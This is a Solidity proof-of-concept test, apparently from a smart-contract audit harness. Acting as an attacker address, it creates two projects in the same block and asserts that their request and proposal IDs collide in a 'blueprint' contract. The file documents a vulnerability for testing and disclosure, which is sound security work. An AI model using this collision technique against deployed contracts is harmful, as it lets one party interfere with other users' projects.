// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 pid1 = keccak256("same-block-pid-1");
        bytes32 pid2 = keccak256("same-block-pid-2");
        string memory param = "eyJ0eXBlIjoiREEifQ==";
        string memory url = "https://a.example";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, param, url);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, param, url);
        vm.stopPrank();

        assertEq(req1, req2, "requestID did not collide across projects");

        (, bytes32 rp1, ) = blueprint.getProjectInfo(pid1);
        (, bytes32 rp2, ) = blueprint.getProjectInfo(pid2);
        assertEq(rp1, rp2, "project proposal IDs differ");
    }
}
